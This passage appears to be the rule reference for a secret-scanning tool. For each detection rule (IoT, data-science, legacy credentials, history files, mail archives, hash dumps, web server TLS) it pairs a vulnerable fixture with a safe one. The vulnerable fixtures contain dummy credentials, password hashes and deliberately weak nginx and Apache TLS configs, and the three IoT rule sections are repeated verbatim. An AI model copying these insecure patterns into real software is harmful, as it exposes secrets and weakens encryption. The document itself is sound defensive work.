**Safe example** ([`src/lib/rules/log-file-rules.test.ts`](../src/lib/rules/log-file-rules.test.ts)):

```text
[2026-12-20T10:00:00Z] INFO Healthcheck passed
Authorization: Bearer [REDACTED]
```

### SEC_IOT_WIFI_CREDENTIALS

**Hardcoded WiFi SSID or Password in Embedded Sketch / Config**

Detects hardcoded WiFi SSID and password literals in Arduino/ESP32 constants, `#define` macros, `WiFi.begin(...)` calls, and ESPHome configs while ignoring placeholders and `!secret` tags.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Arduino (.ino), C/C++ (ESP32), YAML (ESPHome), Python (MicroPython)
- **Disable:** `disabledRules: ["SEC_IOT_WIFI_CREDENTIALS"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
const char* WIFI_PASS = "FactoryWifiSecret2026!";
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
#include "arduino_secrets.h"
WiFi.begin(SECRET_SSID, SECRET_PASS);
```

### SEC_IOT_MQTT_CREDENTIALS

**Hardcoded MQTT Broker Password, URL Credentials, or Device Token**

Detects `mqtt://`/`mqtts://` URLs with embedded passwords, MQTT password constants/calls, and hardcoded IoT device tokens (Blynk, Adafruit AIO, ThingsBoard).

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Arduino (.ino), C/C++ (ESP32), Python, YAML
- **Disable:** `disabledRules: ["SEC_IOT_MQTT_CREDENTIALS"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
const char* MQTT_URL = "mqtts://telemetry:BrokerPass99!@broker.example.com:8883";
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
#define MQTT_PASSWORD SECRET_MQTT_PASS
```

### SEC_IOT_HASS_SECRETS_YAML

**Committed Home Assistant / ESPHome secrets.yaml Credentials**

Flags populated credential entries in committed `secrets.yaml` files while ignoring empty strings and placeholders, recommending `!secret` references and `.gitignore` exclusions.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** YAML (secrets.yaml / secrets.yml)
- **Disable:** `disabledRules: ["SEC_IOT_HASS_SECRETS_YAML"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```yaml
wifi_password: "HomeNetworkSecret99!"
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```yaml
wifi:
  password: !secret wifi_password
```

### SEC_IOT_WIFI_CREDENTIALS

**Hardcoded WiFi SSID or Password in Embedded Sketch / Config**

Detects hardcoded WiFi SSID and password literals in Arduino/ESP32 constants, `#define` macros, `WiFi.begin(...)` calls, and ESPHome configs while ignoring placeholders and `!secret` tags.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Arduino (.ino), C/C++ (ESP32), YAML (ESPHome), Python (MicroPython)
- **Disable:** `disabledRules: ["SEC_IOT_WIFI_CREDENTIALS"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
const char* WIFI_PASS = "FactoryWifiSecret2026!";
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
#include "arduino_secrets.h"
WiFi.begin(SECRET_SSID, SECRET_PASS);
```

### SEC_IOT_MQTT_CREDENTIALS

**Hardcoded MQTT Broker Password, URL Credentials, or Device Token**

Detects `mqtt://`/`mqtts://` URLs with embedded passwords, MQTT password constants/calls, and hardcoded IoT device tokens (Blynk, Adafruit AIO, ThingsBoard).

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Arduino (.ino), C/C++ (ESP32), Python, YAML
- **Disable:** `disabledRules: ["SEC_IOT_MQTT_CREDENTIALS"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
const char* MQTT_URL = "mqtts://telemetry:BrokerPass99!@broker.example.com:8883";
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```cpp
#define MQTT_PASSWORD SECRET_MQTT_PASS
```

### SEC_IOT_HASS_SECRETS_YAML

**Committed Home Assistant / ESPHome secrets.yaml Credentials**

Flags populated credential entries in committed `secrets.yaml` files while ignoring empty strings and placeholders, recommending `!secret` references and `.gitignore` exclusions.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** YAML (secrets.yaml / secrets.yml)
- **Disable:** `disabledRules: ["SEC_IOT_HASS_SECRETS_YAML"]` (family flag: `iotEmbeddedRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```yaml
wifi_password: "HomeNetworkSecret99!"
```

**Safe example** ([`src/lib/rules/iot-embedded-rules.test.ts`](../src/lib/rules/iot-embedded-rules.test.ts)):

```yaml
wifi:
  password: !secret wifi_password
```

### SEC_DS_KAGGLE_CREDENTIALS

**Kaggle API Token or kaggle.json Credentials Exposed**

Detects committed `kaggle.json` API keys and `KAGGLE_KEY` literals, masking the secret value and providing a Kaggle account rotation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** JSON (kaggle.json), Python, Shell, Dotenv
- **Disable:** `disabledRules: ["SEC_DS_KAGGLE_CREDENTIALS"]` (family flag: `dataScienceRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```json
{ "username": "ds_researcher", "key": "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6" }
```

**Safe example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
kaggle_key = os.environ["KAGGLE_KEY"]
```

### SEC_DS_WANDB_KEY

**Weights & Biases (W&B) API Key Exposed**

Detects `wandb_v1_` keys, `WANDB_API_KEY` assignments, and `wandb.login(key=...)` literals using key-name context for ambiguous hex tokens.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Python, Shell, Dotenv, Config
- **Disable:** `disabledRules: ["SEC_DS_WANDB_KEY"]` (family flag: `dataScienceRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
wandb.login(key="wandb_v1_XyZ1234567890AbCdEfGhIjKlMnOpQrSt")
```

**Safe example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
WANDB_API_KEY = os.environ["WANDB_API_KEY"]
```

### SEC_DS_COMET_KEY

**Comet ML API Key Exposed**

Detects hardcoded `COMET_API_KEY`, `.comet.config` `api_key`, and `comet_ml.Experiment(api_key=...)` literals with rotation instructions.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Python, INI (.comet.config), Shell
- **Disable:** `disabledRules: ["SEC_DS_COMET_KEY"]` (family flag: `dataScienceRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
Experiment(api_key="CometApiKeyAbcDef1234567890")
```

**Safe example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
Experiment(api_key=os.getenv("COMET_API_KEY"))
```

### SEC_DS_MLFLOW_CREDENTIALS

**MLflow Tracking Token or Password Exposed**

Detects hardcoded `MLFLOW_TRACKING_TOKEN`, `MLFLOW_TRACKING_PASSWORD`, and MLflow tracking URLs containing embedded passwords.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Python, Shell, Dotenv
- **Disable:** `disabledRules: ["SEC_DS_MLFLOW_CREDENTIALS"]` (family flag: `dataScienceRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
MLFLOW_TRACKING_TOKEN = "mlflow_tok_ProdSecret99887766"
```

**Safe example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```python
MLFLOW_TRACKING_TOKEN = os.environ.get("MLFLOW_TRACKING_TOKEN")
```

### SEC_DS_RENVIRON_SECRET

**Secret or Token Exposed in .Renviron File**

Scans committed `.Renviron` files for populated secret variables and known token formats while ignoring empty template entries.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** R Environment (.Renviron)
- **Disable:** `disabledRules: ["SEC_DS_RENVIRON_SECRET"]` (family flag: `dataScienceRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```text
DATASET_AUTH_TOKEN="RCustomDatasetSecretValue9988"
```

**Safe example** ([`src/lib/rules/data-science-credential-rules.test.ts`](../src/lib/rules/data-science-credential-rules.test.ts)):

```text
EMPTY_API_KEY=
```

### SEC_LEGACY_MAIL_CREDENTIALS

**Hardcoded SMTP / Nodemailer Authentication Password**

Detects hardcoded literal SMTP passwords passed to Python `smtplib` `login()` or Node `nodemailer` `auth.pass` transport configurations while ignoring environment variable lookups.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Python, JavaScript/TypeScript
- **Disable:** `disabledRules: ["SEC_LEGACY_MAIL_CREDENTIALS"]` (family flag: `legacyCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```python
server.login('alerts@example.com', 'SmtpPass2026!')
```

**Safe example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```python
server.login(os.environ['SMTP_USER'], os.getenv('SMTP_PASS'))
```

### SEC_LEGACY_LDAP_BIND_PASSWORD

**Hardcoded LDAP Bind Password**

Flags literal LDAP bind passwords in `simple_bind_s()`, `client.bind()`, `ldapsearch -w`, and `LDAP_BIND_PASSWORD` definitions while ignoring variable references.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Shell, Python, JavaScript/TypeScript
- **Disable:** `disabledRules: ["SEC_LEGACY_LDAP_BIND_PASSWORD"]` (family flag: `legacyCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
ldapsearch -x -H ldap://dir.example.com -D "cn=admin,dc=example,dc=com" -w "LdapSecret99!"
```

**Safe example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
ldapsearch -x -H ldap://dir.example.com -D "$LDAP_BIND_DN" -w "$LDAP_BIND_PASSWORD"
```

### SEC_LEGACY_FTP_URL_CREDENTIALS

**FTP / SFTP URL or Client Login With Embedded Password**

Detects embedded literal passwords inside `ftp://` and `sftp://` URLs and Python `ftplib.login()` calls while masking passwords and ignoring template variables.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Shell, Python, JavaScript/TypeScript, Config
- **Disable:** `disabledRules: ["SEC_LEGACY_FTP_URL_CREDENTIALS"]` (family flag: `legacyCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
sftp://uploader:TransferSecret99@files.example.com/incoming/
```

**Safe example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
sftp://uploader:${SFTP_PASS}@files.example.com/incoming/
```

### SEC_LEGACY_RSYNC_PASSWORD

**Hardcoded Rsync Password Setting**

Flags literal `RSYNC_PASSWORD` assignments, inline `--password=`, and `rsync://user:pass@host` credentials while ignoring variable lookups and `--password-file` paths.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Shell, Python, JavaScript/TypeScript, Config
- **Disable:** `disabledRules: ["SEC_LEGACY_RSYNC_PASSWORD"]` (family flag: `legacyCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
export RSYNC_PASSWORD="RsyncBackupSecret77!"
```

**Safe example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
rsync -avz --password-file=/etc/rsync.secret ./dist backup@host::repo
```

### SEC_LEGACY_CURL_CREDENTIALS

**Hardcoded Credentials in curl -u / --user Command**

Detects hardcoded `user:password` values passed to `curl -u` or `--user` while ignoring shell variable expansions such as `$API_USER:$API_TOKEN`.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Shell, Python, JavaScript/TypeScript
- **Disable:** `disabledRules: ["SEC_LEGACY_CURL_CREDENTIALS"]` (family flag: `legacyCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
curl -sSf -u deploy:CurlApiSecret66! https://artifacts.example.com/build.tar.gz
```

**Safe example** ([`src/lib/rules/legacy-credential-rules.test.ts`](../src/lib/rules/legacy-credential-rules.test.ts)):

```bash
curl -sSf -u "$API_USER:$API_TOKEN" https://artifacts.example.com/build.tar.gz
```

### SEC_HISTORY_FILE_COMMITTED

**Committed Shell or Editor History File**

Flags committed `.bash_history`, `.zsh_history`, `.python_history`, and `.viminfo` files at HIGH severity even when no credential match is present, and recommends adding them to `.gitignore`.

- **CWE:** `CWE-532`
- **Severity:** `HIGH`
- **Languages:** Shell & Editor History (.bash_history, .zsh_history, .python_history, .viminfo)
- **Disable:** `disabledRules: ["SEC_HISTORY_FILE_COMMITTED"]` (family flag: `historyFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/history-file-rules.test.ts`](../src/lib/rules/history-file-rules.test.ts)):

```text
# .bash_history
ls -la
git status
```

**Safe example** ([`src/lib/rules/history-file-rules.test.ts`](../src/lib/rules/history-file-rules.test.ts)):

```text
# .gitignore
.bash_history
.zsh_history
.python_history
.viminfo
```

### SEC_HISTORY_FILE_SECRET

**Credential or Token Exposed in Committed History File**

Scans committed `.bash_history`, `.zsh_history`, `.python_history`, and `.viminfo` lines with secret and CLI credential detectors, reporting masked matches by exact line number with `.gitignore` remediation.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Shell & Editor History (.bash_history, .zsh_history, .python_history, .viminfo)
- **Disable:** `disabledRules: ["SEC_HISTORY_FILE_SECRET"]` (family flag: `historyFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/history-file-rules.test.ts`](../src/lib/rules/history-file-rules.test.ts)):

```text
export GITHUB_TOKEN=ghp_exampletoken1234567890abcdef1234
```

**Safe example** ([`src/lib/rules/history-file-rules.test.ts`](../src/lib/rules/history-file-rules.test.ts)):

```text
export GITHUB_TOKEN=$GITHUB_TOKEN
```

### SEC_WEBSERVER_OUTDATED_TLS

**Web Server Outdated TLS Protocol**

Detects SSLv2, SSLv3, TLSv1, or TLSv1.1 enabled in `ssl_protocols` (nginx) or `SSLProtocol` (Apache).

- **CWE:** `CWE-326`
- **Severity:** `HIGH`
- **Languages:** Nginx, Apache (.conf)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_OUTDATED_TLS"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-nginx.vulnerable.conf`](../src/lib/rules/fixtures/webserver-nginx.vulnerable.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens on;

    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;
    ssl_ciphers ALL:RC4:3DES:MD5:!aNULL;

    location /downloads {
        autoindex on;
    }

    location /api {
        proxy_set_header X-Forwarded-For $http_x_forwarded_for;
        proxy_pass http://127.0.0.1:8080;
    }
}
```

**Safe example** ([`src/lib/rules/fixtures/webserver-nginx.safe.conf`](../src/lib/rules/fixtures/webserver-nginx.safe.conf)):

```nginx
server {
    listen 443 ssl;
    server_name app.example.com;

    server_tokens off;

    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384';
    ssl_prefer_server_ciphers on;

    add_header X-Content-Type-Options "nosniff" always;
    add_header X-Frame-Options "DENY" always;
    add_header Strict-Transport-Security "max-age=63072000; includeSubDomains" always;

    location /downloads {
        autoindex off;
    }

    location /api {
        set_real_ip_from 10.0.0.0/8;
        real_ip_header X-Forwarded-For;
        real_ip_recursive on;
        proxy_set_header X-Forwarded-For $remote_addr;
        proxy_pass http://127.0.0.1:8080;
... (truncated; see src/lib/rules/fixtures/webserver-nginx.safe.conf)
```

### SEC_WEBSERVER_WEAK_CIPHERS

**Web Server Weak TLS Cipher List**

Detects weak ciphers (`RC4`, `3DES`, `MD5`, `NULL`, `EXPORT`, `ADH`) in `ssl_ciphers` (nginx) or `SSLCipherSuite` (Apache).

- **CWE:** `CWE-327`
- **Severity:** `HIGH`
- **Languages:** Nginx, Apache (.conf)
- **Disable:** `disabledRules: ["SEC_WEBSERVER_WEAK_CIPHERS"]` (family flag: `webserverRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/webserver-apache.vulnerable.conf`](../src/lib/rules/fixtures/webserver-apache.vulnerable.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol all -SSLv2 -SSLv3
    SSLCipherSuite HIGH:RC4:3DES:MD5:!aNULL

    ServerTokens Full
    ServerSignature On

    <Directory /var/www/html/uploads>
        Options +Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

**Safe example** ([`src/lib/rules/fixtures/webserver-apache.safe.conf`](../src/lib/rules/fixtures/webserver-apache.safe.conf)):

```apache
<VirtualHost *:443>
    ServerName app.example.com
    DocumentRoot /var/www/html

    SSLEngine on
    SSLProtocol -all +TLSv1.2 +TLSv1.3
    SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384
    SSLHonorCipherOrder on

    ServerTokens Prod
    ServerSignature Off

    Header always set X-Content-Type-Options "nosniff"
    Header always set X-Frame-Options "DENY"
    Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains"

    <Directory /var/www/html/uploads>
        Options -Indexes +FollowSymLinks
    </Directory>

    RemoteIPHeader X-Forwarded-For
    RemoteIPTrustedProxy 10.0.0.0/8 172.16.0.0/12
    ProxyPass /api http://127.0.0.1:8080/
</VirtualHost>
```

### SEC_KEEPASS_DATABASE_EXPORT

**Committed KeePass Database or XML Vault Export**

Detects KeePass `.kdbx` and `.kdb` databases by binary signature (`03 D9 A2 9A`) and non-empty `&lt;KeePassFile&gt;` XML exports regardless of file extension, flagging at CRITICAL severity with full-vault credential rotation guidance.

- **CWE:** `CWE-312`
- **Severity:** `CRITICAL`
- **Languages:** KeePass (*.kdbx, *.kdb, XML)
- **Disable:** `disabledRules: ["SEC_KEEPASS_DATABASE_EXPORT"]` (family flag: `passwordManagerRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/password-manager-keepass.vulnerable.kdbx`](../src/lib/rules/fixtures/password-manager-keepass.vulnerable.kdbx)):

```text
<KeePassFile>
  <Meta><Generator>KeePass</Generator></Meta>
  <Root><Group><Entry><String><Key>Password</Key><Value>...</Value></String></Entry></Group></Root>
</KeePassFile>
```

**Safe example** ([`src/lib/rules/fixtures/password-manager.safe.json`](../src/lib/rules/fixtures/password-manager.safe.json)):

```json
{
  "encrypted": false,
  "folders": [],
  "items": []
}
```

### SEC_MAIL_ARCHIVE_ARTIFACT

**Committed Mail Archive Artifact (PST, MBOX, EML)**

Detects committed Outlook PST (`!BDN` signature), Unix MBOX, and RFC 5322 EML mail archives regardless of filename, flagging them as sensitive artifacts even when no secret is present.

- **CWE:** `CWE-200`
- **Severity:** `MEDIUM`
- **Languages:** Mail Archives (*.pst, *.mbox, *.eml)
- **Disable:** `disabledRules: ["SEC_MAIL_ARCHIVE_ARTIFACT"]` (family flag: `mailArchiveRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/mail-archive-eml.vulnerable.eml`](../src/lib/rules/fixtures/mail-archive-eml.vulnerable.eml)):

```text
From: noreply@portal.acme-corp.internal
To: engineer@acme-corp.internal
Subject: Password Reset Request
Date: Mon, 21 Dec 2026 10:00:00 +0000
Message-ID: <reset-001@portal.acme-corp.internal>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="BOUNDARY-EML-01"

--BOUNDARY-EML-01
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: 7bit

Use this one-time link to reset your password:
https://portal.acme-corp.internal/reset-password?token=rst_9kL3mP8qR2vW5xZ7yA4cF6hJ1nQ

--BOUNDARY-EML-01
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: base64

REVQTE9ZX0FQSV9TRUNSRVQ9InByb2RfbWFpbF9zZWNyZXRfOEsybVA5eFE0d0w3blIzdlQ2eVoiCg==
--BOUNDARY-EML-01--
```

**Safe example** ([`src/lib/rules/fixtures/mail-archive-eml.safe.txt`](../src/lib/rules/fixtures/mail-archive-eml.safe.txt)):

```text
// Non-mail release notes and plain HTTP client documentation
export interface ReleaseNote {
  version: string;
  author: string;
  date: string;
}

export const LATEST_RELEASE: ReleaseNote = {
  version: "1.4.0",
  author: "Release Engineering",
  date: "2026-12-21",
};
```

### SEC_MAIL_ARCHIVE_SECRET

**Secret or Password Reset Token Inside Mail Archive**

Decodes EML and MBOX MIME text bodies (`base64`, `quoted-printable`, plain text, and `message/rfc822` parts) within a configurable size cap, scans for secrets and password reset link tokens, and reports findings with the message index and masked values.

- **CWE:** `CWE-312`
- **Severity:** `HIGH`
- **Languages:** Mail Archives (*.mbox, *.eml)
- **Disable:** `disabledRules: ["SEC_MAIL_ARCHIVE_SECRET"]` (family flag: `mailArchiveRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/mail-archive-mbox.vulnerable.mbox`](../src/lib/rules/fixtures/mail-archive-mbox.vulnerable.mbox)):

```text
From build-bot@acme-corp.internal Mon Dec 21 09:15:00 2026
From: Build Bot <build-bot@acme-corp.internal>
To: dev-team@acme-corp.internal
Subject: Nightly Build Status
Date: Mon, 21 Dec 2026 09:15:00 +0000
Message-ID: <build-100@acme-corp.internal>

All nightly checks completed cleanly.

From security@acme-corp.internal Mon Dec 21 09:20:00 2026
From: Security Ops <security@acme-corp.internal>
To: oncall@acme-corp.internal
Subject: Provisioned Webhook Signing Secret
Date: Mon, 21 Dec 2026 09:20:00 +0000
Message-ID: <sec-101@acme-corp.internal>
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: quoted-printable

Store this signing secret in your vault:
AUTH_WEBHOOK_SECRET=3D"wh_mail_mbox_token_7X9cV4bN2mK8pQ5s"
```

**Safe example** ([`src/lib/rules/fixtures/mail-archive-eml.safe.txt`](../src/lib/rules/fixtures/mail-archive-eml.safe.txt)):

```text
// Non-mail release notes and plain HTTP client documentation
export interface ReleaseNote {
  version: string;
  author: string;
  date: string;
}

export const LATEST_RELEASE: ReleaseNote = {
  version: "1.4.0",
  author: "Release Engineering",
  date: "2026-12-21",
};
```

### SEC_DUMP_SQL_PASSWORD_HASHES

**SQL User Table INSERT Dump Containing Password Hashes**

Detects SQL `INSERT` statements for user-like tables (`users`, `accounts`, `auth_user`) or `(email, password_hash)` columns containing bcrypt, argon2, scrypt, or PBKDF2 hashes regardless of filename. Reports counts and masked samples without exposing raw hashes or emails, lowering seed dumps with dummy emails to `LOW`.

- **CWE:** `CWE-312`
- **Severity:** `HIGH`
- **Languages:** SQL, Text Dumps (.sql, .txt, .dat, any extension)
- **Disable:** `disabledRules: ["SEC_DUMP_SQL_PASSWORD_HASHES"]` (family flag: `userDumpRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/user-dump-sql.vulnerable.txt`](../src/lib/rules/fixtures/user-dump-sql.vulnerable.txt)):

```sql
INSERT INTO users (id, email, password_hash) VALUES (1, 'alice.corp@acmecorp.io', '$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW');
INSERT INTO users (id, email, password_hash) VALUES (2, 'bob.ops@acmecorp.io', '$argon2id$v=19$m=65536,t=3,p=4$c29tZXNhbHR2YWx1ZQ$R9h7cIPz0giURNNX3kh2OPST9PgBkqquzi');
INSERT INTO users (id, email, password_hash) VALUES (3, 'carol@acmecorp.io', 'pbkdf2_sha256$600000$abcdefghijkl$R9h7cIPz0giURNNX3kh2OPST9PgBkqquzi');
```

**Safe example** ([`src/lib/rules/fixtures/user-dump-sql.safe.txt`](../src/lib/rules/fixtures/user-dump-sql.safe.txt)):

```sql
INSERT INTO products (id, sku, description) VALUES (1, 'SKU-100', 'Standard widget');
INSERT INTO categories (id, slug, label) VALUES (1, 'hardware', 'Hardware');
```

### SEC_DUMP_CSV_PASSWORD_HASHES

**CSV User Export Containing Password Hashes**

Detects CSV headers with user/email and password hash columns accompanied by bcrypt, argon2, scrypt, or PBKDF2 rows regardless of filename. Reports counts and masked samples without exposing raw emails or hashes, lowering dummy-email seed files to `LOW`.

- **CWE:** `CWE-312`
- **Severity:** `HIGH`
- **Languages:** CSV / TSV (.csv, .tsv, .txt, any extension)
- **Disable:** `disabledRules: ["SEC_DUMP_CSV_PASSWORD_HASHES"]` (family flag: `userDumpRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/user-dump-csv.vulnerable.csv`](../src/lib/rules/fixtures/user-dump-csv.vulnerable.csv)):

```csv
id,email,password_hash,role
1,alice.corp@acmecorp.io,$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW,admin
2,dave.eng@acmecorp.io,$scrypt$ln=16384,r=8,p=1$c29tZXNhbHR2YWx1ZQ$R9h7cIPz0giURNNX3kh2OPST9PgBkqquzi,user
```

**Safe example** ([`src/lib/rules/fixtures/user-dump-csv.safe.csv`](../src/lib/rules/fixtures/user-dump-csv.safe.csv)):

```csv
id,email,display_name,role
1,alice@example.com,Alice Demo,viewer
2,bob@example.org,Bob Demo,editor
```

### SEC_FW_CONFIG_WEB_CONFIG

**Hardcoded Credentials or Machine Key in ASP.NET web.config**

Parses `web.config` `&lt;connectionStrings&gt;`, `&lt;machineKey&gt;`, and `&lt;appSettings&gt;` blocks for literal passwords and keys while ignoring `AutoGenerate` and `${...}` placeholders.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** XML (web.config)
- **Disable:** `disabledRules: ["SEC_FW_CONFIG_WEB_CONFIG"]` (family flag: `frameworkConfigRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/fw-config-web.vulnerable.config`](../src/lib/rules/fixtures/fw-config-web.vulnerable.config)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <connectionStrings>
    <add name="PrimaryDb" connectionString="Server=sql.internal.example.com;Database=Orders;User Id=app_svc;Password=WebConfigSqlSecret9Q7wR5t;" providerName="System.Data.SqlClient" />
  </connectionStrings>
  <system.web>
    <machineKey validationKey="9A8B7C6D5E4F3A2B1C0D9E8F7A6B5C4D3E2F1A0B9C8D7E6F" decryptionKey="1A2B3C4D5E6F7A8B9C0D1E2F3A4B5C6D7E8F9A0B1C2D3E4F" validation="HMACSHA256" decryption="AES" />
  </system.web>
</configuration>
```

**Safe example** ([`src/lib/rules/fixtures/fw-config-web.safe.config`](../src/lib/rules/fixtures/fw-config-web.safe.config)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <connectionStrings>
    <add name="PrimaryDb" connectionString="Server=localhost;Database=Orders;Integrated Security=True;" providerName="System.Data.SqlClient" />
    <add name="EnvDb" connectionString="Server=sql.internal;Database=Orders;User Id=app;Password=${DB_PASSWORD};" providerName="System.Data.SqlClient" />
  </connectionStrings>
  <system.web>
    <machineKey validationKey="AutoGenerate,IsolateApps" decryptionKey="AutoGenerate,IsolateApps" validation="HMACSHA256" decryption="AES" />
  </system.web>
</configuration>
```

### SEC_FW_CONFIG_APPSETTINGS

**Hardcoded Connection Strings or Secrets in appsettings.json**

Parses `appsettings.json` `ConnectionStrings` and secret JSON property paths for literal credentials while skipping `Trusted_Connection=True` and `${...}` placeholders.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** JSON (.NET appsettings.json)
- **Disable:** `disabledRules: ["SEC_FW_CONFIG_APPSETTINGS"]` (family flag: `frameworkConfigRulesEnabled: false`)

